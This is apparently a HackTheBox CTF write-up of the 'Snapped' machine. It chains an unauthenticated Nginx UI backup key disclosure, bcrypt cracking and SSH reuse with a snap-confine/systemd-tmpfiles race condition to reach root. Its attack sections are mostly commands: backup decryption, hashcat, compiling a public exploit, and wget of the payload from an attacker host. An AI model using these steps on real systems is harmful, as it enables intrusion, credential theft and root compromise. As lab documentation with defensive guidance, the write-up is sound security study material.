---
tags:
  - CTF
  - HackTheBox
  - writeup
  - nginx-ui
  - cve-2026-27944
  - cve-2026-3888
  - snap-confine
  - systemd-tmpfiles
  - bcrypt
  - backup-disclosure
  - aes-cbc
  - linux-privesc
difficulty: Hard
platform: HackTheBox
date: 2026-05-21
status: Pwned ✅
flags:
  user: 0206e4a579cc2c2e301757a9bb7e8324
  root: bc98afddce58be4c70a7b8cddbd5803a
---

# Snapped — HackTheBox

## Summary

Linux Hard box exploiting an unauthenticated backup-disclosure vulnerability in Nginx UI 2.3.2 (CVE-2026-27944) to recover AES-256-CBC backup encryption keys via the `X-Backup-Security` response header. Decrypting the backup yielded the application's SQLite database, from which the `jonathan` user's bcrypt hash was cracked to `linkinpark`, granting SSH access and the user flag. Root was achieved via CVE-2026-3888, a TOCTOU race between `snap-confine` and `systemd-tmpfiles` on Ubuntu 24.04 with vulnerable snapd 2.63.1+24.04 and an unusually aggressive `/tmp` cleanup configuration (4-minute aging instead of the default 30 days).

---

## Flags

| Flag | Value |
|---|---|
| User flag | `0206e4a579cc2c2e301757a9bb7e8324` |
| Root flag | `bc98afddce58be4c70a7b8cddbd5803a` |

---

## Enumeration

```bash
# /etc/hosts entries
echo "<IP> snapped.htb admin.snapped.htb" | sudo tee -a /etc/hosts

# Full TCP scan
sudo nmap -sS -p- --min-rate 5000 -Pn <IP> -oN nmap.full
# 22/tcp ssh, 80/tcp http only

# Service detection
sudo nmap -sCV -p22,80 -Pn <IP> -oN nmap.cv
# OpenSSH 9.6p1 Ubuntu 3ubuntu13.15  -> Ubuntu 24.04
# nginx 1.24.0 (Ubuntu)
# http-title: Snapped — Infrastructure. Orchestration. Control.
```

Landing page at `snapped.htb` is a static marketing site referencing "Yuza Tech Park, Yamagata Prefecture, Japan" and APAC infrastructure modules. No login forms, no API endpoints, no JS framework — strong indicator that the real attack surface lives on a subdomain.

```bash
# Subdomain fuzzing with custom wordlist seeded from page hints
# (yuza, yuzatech, apac, modules, edge, gateway, etc.)
ffuf -u http://<IP>/ \
  -H "Host: FUZZ.snapped.htb" \
  -w /tmp/snapped_hints.txt \
  -fs 154 -t 30
# admin.snapped.htb: code=200 size=1407
# All other vhosts redirect (302, 154 bytes) to the main site
```

`admin.snapped.htb` returns a 200 with a 1407-byte HTML response. The page title is `Nginx UI` with a PWA manifest — a Vue-based SPA wrapper around the Nginx UI Go application.

> [!tip]
> **Custom-wordlist subdomain enumeration**
> When standard subdomain wordlists turn up nothing useful, extract keyword candidates from the page copy itself. The Snapped landing page named specific regions, modules, and a city. A 50-line custom wordlist combining those terms with common admin vhost names found `admin.snapped.htb` immediately when a 20,000-entry generic list missed it.

```bash
# Pull JS bundle to identify the Nginx UI version
curl -s http://admin.snapped.htb/assets/index-DoHxQupa.js -o admin.js
grep -oE 'version["\047:]+[0-9.]+' admin.js | sort -u
# Reveals version-related strings but not the actual server version

# Probe known Nginx UI endpoints to fingerprint vulnerable surfaces
for endpoint in api/install api/auth api/login api/auto_backup \
                api/settings api/backup mcp mcp_message api/restore; do
  code=$(curl -s -o /dev/null -w "%{http_code}" "http://admin.snapped.htb/$endpoint")
  echo "/$endpoint: $code"
done
# /api/install: 200    <- system claims to be in install state
# /api/backup: 200     <- unauthenticated backup download
# /api/restore: 500    <- endpoint exists, errored on empty body
# /mcp_message: 400    <- endpoint exists, wants sessionId
# /mcp: 403            <- AuthRequired middleware active
```

The combination `/api/backup` returning 200 unauthenticated + `/mcp_message` reachable without auth narrows the candidate set to two known CVE classes: CVE-2026-27944 (backup key disclosure) and CVE-2026-33032 (MCPwn). The backup disclosure is the simpler path — it directly leaks the AES key needed to decrypt the backup archive.

---

## Step 1 — CVE-2026-27944: Unauthenticated Backup Key Disclosure

The `/api/backup` endpoint returns a ZIP archive of the application's encrypted state. The AES-256-CBC encryption key and IV are leaked in the `X-Backup-Security` response header in base64-encoded `key:iv` format.

```bash
# Pull the backup with full headers visible
curl -s -D backup.headers http://admin.snapped.htb/api/backup -o backup.bin

cat backup.headers
# X-Backup-Security: L509Nyu99XiZznskpdNwwMHrWVjlNh3eMmtmCRMW5go=:qpR7ilqk5rtJ8moppFKq6w==
# Content-Type: application/zip

# Parse key and IV
HEADER=$(grep -i 'X-Backup-Security' backup.headers | awk '{print $2}' | tr -d '\r')
KEY_HEX=$(echo "$HEADER" | cut -d: -f1 | base64 -d | xxd -p -c 64)
IV_HEX=$(echo "$HEADER" | cut -d: -f2 | base64 -d | xxd -p -c 64)
echo "Key: $KEY_HEX"       # 32 bytes  -> AES-256
echo "IV:  $IV_HEX"        # 16 bytes  -> CBC

# Unzip the outer archive
mkdir -p backup_extracted && unzip -o backup.bin -d backup_extracted/
# hash_info.txt, nginx-ui.zip, nginx.zip
# Each inner file is AES-256-CBC encrypted
```

> [!note]
> **Backup chain anatomy**
> Nginx UI backups are double-layered: a plaintext ZIP envelope containing AES-256-CBC encrypted files (one for the application config and database, one for the nginx config tree, plus a metadata file with SHA256 hashes for integrity verification). The encryption key is stored only in the `X-Backup-Security` header, which the unauthenticated endpoint exposes to anyone who can reach it.

```bash
# Decrypt each encrypted file
for f in hash_info.txt nginx-ui.zip nginx.zip; do
  openssl enc -d -aes-256-cbc -K $KEY_HEX -iv $IV_HEX \
    -in backup_extracted/$f \
    -out backup_extracted/${f}.dec
done

# Metadata reveals the exact Nginx UI version
cat backup_extracted/hash_info.txt.dec
# nginx-ui_hash: 4972910ff9c992385fea06ddedd36d10b300b93a9eb3f6fbd359b96fd574e9e8
# nginx_hash: d58158bf2eae296f367c4052689580a12d4750840fd1f98f62c7508ef4742e6f
# timestamp: 20260521-231219
# version: 2.3.2                       <- pre-2.3.4, vulnerable to MCPwn too

# Unzip the decrypted inner archives
unzip -o backup_extracted/nginx-ui.zip.dec -d backup_extracted/nginx-ui/
# app.ini, database.db
unzip -o backup_extracted/nginx.zip.dec -d backup_extracted/nginx/
# Full nginx config tree
```

---

## Step 2 — Application Secret and User Hash Extraction

The decrypted `app.ini` exposes every cryptographic secret the application uses:

```ini
[app]
JwtSecret = 6c4af436-035a-4942-9ca6-172b36696ce9

[crypto]
Secret = 5c942292647d73f597f47c0be2237bf7347cdb70a0e8e8558e448318862357d6

[node]
Secret = c64d7ca1-19cb-4ebe-96d4-49037e7df78e

[terminal]
StartCmd = login
```

```bash
# The SQLite database contains the user accounts with bcrypt hashes
sqlite3 backup_extracted/nginx-ui/database.db "SELECT name, password FROM users;"
# 1|admin    |$2a$10$8YdBq4e.WeQn8gv9E0ehh.quy8D/4mXHHY4ALLMAzgFPTrIVltEvm
# 2|jonathan |$2a$10$8M7JZSRLKdtJpx9YRUNTmODN.pKoBsoGCBi5Z8/WVGO2od9oCSyWq
```

The presence of `jonathan` as an application user is the connecting thread — if that name matches a Linux user on the host and the password is reused, the application database becomes an SSH credential dump.

---

## Step 3 — Crack bcrypt with Hashcat

```bash
# Extract hashes for cracking
sqlite3 backup_extracted/nginx-ui/database.db "SELECT password FROM users;" > bcrypt.hashes

# Hashcat against rockyou on RTX 4090
hashcat -m 3200 -a 0 bcrypt.hashes /usr/share/wordlists/rockyou.txt --status
# $2a$10$8M7JZSRLKdtJpx9YRUNTmODN.pKoBsoGCBi5Z8/WVGO2od9oCSyWq:linkinpark
# jonathan cracked, admin still cracking (and not needed)
```

> [!tip]
> **bcrypt cost 10 cracks fast against rockyou**
> Bcrypt is intentionally slow but at cost factor 10 (the default for most applications) a modern GPU like the RTX 4090 processes the entire rockyou wordlist for a single hash in under a minute. Application bcrypt hashes are almost always cost 10 — cost is sometimes raised to 12 for high-security applications, but never seen in default Nginx UI configurations.

---

## Step 4 — SSH Foothold and User Flag

```bash
sshpass -p 'linkinpark' ssh -o StrictHostKeyChecking=no jonathan@<IP>
# id -> uid=1000(jonathan) gid=1000(jonathan) groups=1000(jonathan)
# cat ~/user.txt -> 0206e4a579cc2c2e301757a9bb7e8324
# sudo -l -> Sorry, user jonathan may not run sudo on snapped.
```

---

## Step 5 — Privilege Enumeration Identifies CVE-2026-3888 Surface

Initial enumeration showed no obvious privesc handle: no sudo rights, no `docker`/`lxd` group, only standard groups, no SUID binaries beyond the Ubuntu defaults. Two anomalies stood out:

1. The `/usr/local/bin/nginx-ui` binary owned by UID `1001`, a user that does not exist in `/etc/passwd` (orphan UID, likely a build-environment artifact preserved through deployment).
2. Snap fully installed with snap-confine SUID at `/snap/snapd/21759/usr/lib/snapd/snap-confine`, version 2.63.

The box name "Snapped" was a deliberate hint pointing at the snap subsystem. Researching recent snap-confine CVEs surfaced CVE-2026-3888 — a Qualys-disclosed local privilege escalation affecting Ubuntu Desktop 24.04+ with snapd before 2.73+ubuntu24.04.1. The vulnerability exploits a TOCTOU race between snap-confine and systemd-tmpfiles cleanup of the `/tmp/.snap` directory.

The default exploit window is 10-30 days (the default tmpfiles aging threshold for `/tmp`). This box made the exploit feasible in a CTF time window by setting an aggressive cleanup policy:

```bash
cat /usr/lib/tmpfiles.d/tmp.conf
# Clear tmp directories separately, to make them easier to override
# D /tmp 1777 root root 4m         <-- 4 MINUTES, not the default 10d

systemctl list-timers systemd-tmpfiles-clean.timer --no-pager
# Fires every 60 seconds
```

> [!important]
> **The `/tmp` cleanup interval IS the privesc enabler**
> CVE-2026-3888 has a CVSS 7.8 score but "High" attack complexity precisely because the default exploitation window requires 10-30 days of patience. When a system administrator (or CTF designer) tunes `D /tmp` to a short age threshold like 4 minutes, the same vulnerability becomes a routine privesc that finishes in under five minutes per attempt. Always check `/usr/lib/tmpfiles.d/tmp.conf` and any overrides in `/etc/tmpfiles.d/` when snap-confine is present.

---

## Step 6 — CVE-2026-3888: snap-confine TOCTOU Race

Used the working PoC from `TheCyberGeek/CVE-2026-3888-snap-confine-systemd-tmpfiles-LPE`. Two variants exist — SUID (Ubuntu 24.04, firefox target) and Capabilities (Ubuntu 25.10, snap-store target). Ubuntu 24.04 + snap-confine SUID matched the SUID variant.

The exploit chain (7 phases):
1. Re-exec under `systemd-run --user --scope` to satisfy snap's cgroup requirement
2. Enter the firefox snap sandbox via snap-confine
3. Wait for systemd-tmpfiles to delete the stale `/tmp/.snap` mimic directory
4. Destroy the cached mount namespace by invoking snap-confine with an invalid base
5. Race snap-confine's `/usr/lib/x86_64-linux-gnu` mimic bind-mount with AF_UNIX socket backpressure
6. After winning the race, overwrite `ld-linux-x86-64.so.2` with a custom payload that calls `setreuid(0,0) + execve`
7. Trigger SUID snap-confine which loads the poisoned dynamic linker as root

```bash
# Cross-compile static binaries on Kali (target has no gcc)
cd ~/ctf/snapped
git clone https://github.com/TheCyberGeek/CVE-2026-3888-snap-confine-systemd-tmpfiles-LPE.git
cd CVE-2026-3888-snap-confine-systemd-tmpfiles-LPE

gcc -O2 -static -o exploit exploit_suid.c
gcc -nostdlib -static -Wl,--entry=_start -o librootshell.so librootshell_suid.c

# Stage for HTTP delivery
mkdir -p /tmp/snapped_xfer && cp exploit librootshell.so /tmp/snapped_xfer/
(cd /tmp/snapped_xfer && python3 -m http.server 8888) &
```

```bash
# On target as jonathan
# IMPORTANT: stage outside /tmp because the box cleans /tmp every 4 minutes
mkdir -p ~/.cache/x && cd ~/.cache/x
wget -q http://<ATTACKER_IP>:8888/exploit
wget -q http://<ATTACKER_IP>:8888/librootshell.so
chmod +x exploit librootshell.so

# Run interactively with -s (skip wait); when polkit prompts for root pw, hit Enter
./exploit ./librootshell.so -s
```

> [!warning]
> **Never stage exploits in `/tmp` on a box with aggressive tmpfiles cleanup**
> First attempt placed the exploit in `/tmp/.x` — about 4 minutes after the previous run, systemd-tmpfiles deleted the directory mid-loop. Suddenly `./exploit: No such file or directory` errors flooded the loop while no obvious failure mode in the exploit had occurred. Staging in `~/.cache/x` solved it permanently. Whenever an exploit fails inexplicably on retry, check whether the binary still exists before assuming a logic error.

> [!tip]
> **The `-s` flag bypasses the broken wait**
> Phase 2 of this exploit polls `/proc/<inner_pid>/root/tmp/.snap` — the sandbox-internal path. But systemd-tmpfiles runs in the host namespace and cleans the host's `/tmp`, never seeing the sandbox-internal `.snap`. The bare wait will run indefinitely (or until the inner shell dies). The `-s` flag triggers a manual cleanup attempt that fails on polkit auth, but the exploit's code path explicitly says `[!] .snap still present — continuing anyway.` and proceeds to Phase 3 regardless. The polkit prompt requires manual Enter (or wrong password) to clear — don't pipe `/dev/null` into stdin, that hangs polkit indefinitely.

> [!note]
> **`[-] race failed` is sometimes a false negative**
> The first interactive attempt printed `[-] ld-linux still owned by root — race failed` but Phase 4 had already reported `[+] SWAP DONE — race won!`. Phase 5's verification window can read stale state when the swap is in-flight. Subsequent attempts succeeded with `[+] ld-linux owned by uid 1000 (attacker). Race confirmed.` This race is inherently flaky — expect to run 2-3 times in the worst case.

```
================================================================
  ROOT SHELL: /var/snap/firefox/common/bash -p
================================================================
bash-5.1# id
uid=1000(jonathan) gid=1000(jonathan) euid=0(root) groups=1000(jonathan)
bash-5.1# cat /root/root.txt
bc98afddce58be4c70a7b8cddbd5803a
```

The exploit drops a SUID-root bash at `/var/snap/firefox/common/bash` (mode 4755). Running it with `-p` preserves the euid=0 and gives effective root for file access, even though the real uid remains 1000.

---

## Attack Chain Summary

```
/etc/hosts: snapped.htb -> nmap discovers ports 22, 80
  -> snapped.htb landing page (static brochure)
  -> custom keyword wordlist from page copy
    -> admin.snapped.htb (Nginx UI 2.3.2)

CVE-2026-27944: GET /api/backup unauthenticated
  -> X-Backup-Security: <key>:<iv> response header
  -> AES-256-CBC decrypt backup.zip
    -> app.ini: JwtSecret, Crypto.Secret, Node.Secret
    -> database.db: admin and jonathan bcrypt hashes

hashcat -m 3200 rockyou
  -> jonathan: linkinpark

SSH jonathan@<IP>: linkinpark
  -> user.txt

snapd 2.63.1+24.04 vulnerable to CVE-2026-3888
  + /usr/lib/tmpfiles.d/tmp.conf: D /tmp 1777 root root 4m
  + systemd-tmpfiles-clean.timer every 60s
  -> TheCyberGeek CVE-2026-3888 PoC (SUID variant)
  -> cross-compile static on Kali, transfer via HTTP
  -> stage in ~/.cache/x (NOT /tmp)
  -> ./exploit ./librootshell.so -s
    -> Phase 4: race snap-confine bind-mount
    -> Phase 6: poisoned ld-linux loads with euid=0
    -> /var/snap/firefox/common/bash (SUID root)
      -> /root/root.txt
```

---

## Key Concepts

**Unauthenticated Backup Disclosure Pattern**
Modern web applications often expose backup or export functionality that bundles application state into a single archive. When that archive is encrypted, the encryption key must travel somewhere accessible to legitimate clients — and the implementation choice of putting it in a custom response header on the same unauthenticated endpoint is a common design failure. Nginx UI's CVE-2026-27944 is identical in shape to backup-disclosure flaws found in network device management UIs, CI/CD platforms, and CMS systems. Whenever an application offers backup download, check whether the endpoint requires authentication AND whether the encryption keys are delivered separately from the encrypted bundle. Both controls need to hold.

**TOCTOU Races in Privileged Helpers**
snap-confine is a setuid-root binary that orchestrates mount namespace setup, AppArmor policy loading, and cgroup enforcement for snap applications. Each of those operations involves file system state checks followed by privileged operations on the checked paths. CVE-2026-3888 exploits the gap between snap-confine validating `/tmp/.snap`'s existence and actually bind-mounting its contents into the sandbox. Between those two operations, an attacker who controls a parallel cleanup mechanism (systemd-tmpfiles) can swap the directory's contents. The same pattern appears in CVE-2021-44731 (snap-confine race against the calling user) and is a recurring failure mode for any privileged helper that operates on attacker-influenced paths.

**Aging-based Timing Vulnerabilities**
Several recent local privesc vulnerabilities depend on time-delayed system maintenance operations: tmpfiles cleanup, log rotation, package cache expiry, certificate renewal. The default windows make these vulnerabilities theoretical for most CTF time scales, but configuration changes (intentional or accidental) can collapse the window. When enumerating a target with these systemd timers active, check the actual aging thresholds in `/usr/lib/tmpfiles.d/` and `/etc/tmpfiles.d/` rather than assuming defaults. A 30-day vulnerability becomes a 5-minute vulnerability when the admin aggressively trims `/tmp`.

**Sandbox-Internal Paths vs Host Paths**
The CVE-2026-3888 PoC's Phase 2 wait polls `/proc/<inner>/root/tmp/.snap` — a path inside the exploit-created sandbox namespace. systemd-tmpfiles-clean.service runs in the host namespace and operates on the host's `/tmp` mount, which is a different tmpfs inode than the sandbox's `/tmp`. The PoC's "wait for cleanup" loop will run forever on a box where the sandbox is a private tmpfs. This is why `-s` (skip wait) exists in the PoC — it acknowledges that the natural wait condition can be unreachable depending on how snap-confine was invoked. Future TOCTOU-race PoCs targeting similar boundaries should design the polling to be independent of the host's view.

**Snap Sandbox Escape via SUID Drop**
Once code executes as root inside the snap sandbox, escaping the sandbox to host-visible root requires placing a SUID binary in a path that's bind-mounted from the host (not from a read-only squashfs). `/var/snap/<snap>/common/` is one such path — it's a host directory bind-mounted into the sandbox at the same path. Dropping a SUID bash there is visible to the host filesystem as soon as the sandbox exits, and any host user (specifically the attacker) can execute it. This is the canonical sandbox-escape pattern for snap-targeted privescs.

---

## Detection / Defense

| Control | What it Prevents |
|---|---|
| Authentication on `/api/backup` endpoint (Nginx UI ≥2.3.3) | Unauthenticated key disclosure via X-Backup-Security header |
| Update snapd to 2.73+ubuntu24.04.1 or newer | CVE-2026-3888 snap-confine TOCTOU race |
| Default `/tmp` cleanup of 10d (don't tune to minutes) | Collapsed exploit window for aging-based privescs |
| `auditd` rule on `/tmp/.snap` create after recent delete | Detects the recreate-after-cleanup signature |
| Block SUID execution under `/var/snap/*/common/` via AppArmor | Prevents the sandbox-escape SUID drop |
| Host monitoring for `snap-confine` invocation by non-snap user shells | Anomaly indicator for privesc attempts |

---

## Dead Ends

| Approach | Why It Failed |
|---|---|
| `/mcp_message` direct exploitation (CVE-2026-33032) | `/mcp` SSE endpoint returned 403 (AuthRequired middleware active), no easy unauth path to a sessionId. Backup-disclosure path was cleaner. |
| `/api/restore` (CVE-2026-42238) | Returned 500 on empty body but the 10-minute unauth window had already closed (`lock:true,timeout:false` from `/api/install` confirmed). |
| `find /etc -writable` privesc | All hits were symlinks to `/dev/null` (masked services). `test -w` falsely reports the symlink target as writable. Always re-verify with actual writes before pivoting. |
| Staging exploit in `/tmp` | systemd-tmpfiles deleted it after 4 minutes mid-retry-loop. Move to `~/.cache/x` permanently for any multi-attempt exploit. |
| `./exploit ./librootshell.so < /dev/null` | Closed stdin caused polkit prompt to hang indefinitely instead of failing fast. Always run the polkit-touching path interactively. |
| First interactive race attempt | Phase 5 verification reported `[-] race failed` despite Phase 4 swap success. Subsequent attempts succeeded. The race is flaky — budget 2-3 attempts. |

---

## Tools

| Tool | Purpose |
|---|---|
| `nmap` | Port scanning and service detection |
| `ffuf` | Subdomain enumeration with custom hint wordlist |
| `curl` | API endpoint probing, header extraction |
| `openssl enc -d -aes-256-cbc` | Decrypting AES-256-CBC backup files |
| `sqlite3` | Reading the application database for user hashes |
| `hashcat -m 3200` | bcrypt cracking against rockyou (RTX 4090) |
| `sshpass` | SSH with the cracked password |
| `gcc -O2 -static` | Cross-compiling exploit and payload for the target |
| `python3 -m http.server` | Local exploit delivery |
| `TheCyberGeek/CVE-2026-3888 PoC` | snap-confine TOCTOU race exploit |

---

## Lessons Learned

1. **Backup endpoints are unauth disclosure risks even when the data is encrypted.** If the key travels in a same-origin header, the encryption is decorative. Always test backup/export endpoints both for authentication AND for key separation.

2. **Aggressive tmpfiles cleanup collapses time-delayed CVE windows.** When `/tmp` ages files in minutes instead of days, vulnerabilities like CVE-2026-3888 transform from theoretical multi-day attacks into routine 5-minute privescs. Check `/usr/lib/tmpfiles.d/tmp.conf` and `/etc/tmpfiles.d/` against defaults early in enumeration.

3. **Stage exploits outside `/tmp` on any Linux target.** Even default Ubuntu policies clean `/tmp` files older than 10 days, and tuned policies can clean within minutes. Use `~/.cache/`, `/var/tmp/`, or a custom dir in the user's home. Treat `/tmp` as scratch space for single-shot operations only.

4. **Read PoC source before retrying with flags.** The CVE-2026-3888 PoC's documented behavior didn't match what `-s` actually did. Reading the Phase 2 source revealed that `-s` triggers a polkit-protected command that will fail, but the code explicitly "continues anyway" — making `-s` effective even though the PoC author described it as needing root. Don't trust READMEs when source is available.

5. **Race-condition exploits report false failures.** Phase 5's "race failed" message can be wrong because the verification read happens during the swap's in-flight window. Always verify success conditions independently of the exploit's own reporting — check for the dropped SUID binary directly.

6. **Custom wordlists from page copy beat generic lists for niche apps.** A 50-line wordlist seeded from the landing page's actual text found the admin subdomain that a 20,000-line generic list missed. The signal-to-noise advantage of context-specific lists outweighs raw wordlist size on small-deployment targets.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `ffuf` | Subdomain and directory fuzzing |
| `curl` | API probing, response inspection |
| `openssl` | AES-256-CBC decryption |
| `sqlite3` | Database extraction |
| `hashcat` | bcrypt password cracking |
| `sshpass` | Password-based SSH |
| `gcc` | Static cross-compilation of exploit binaries |
| `python3 http.server` | Local file delivery |
| `wget` | Target-side exploit download |
| `systemd-run` | Wrapping exploit in user scope cgroup (driven by PoC internally) |

---

*HackTheBox — Snapped | Pwned in 44 minutes*
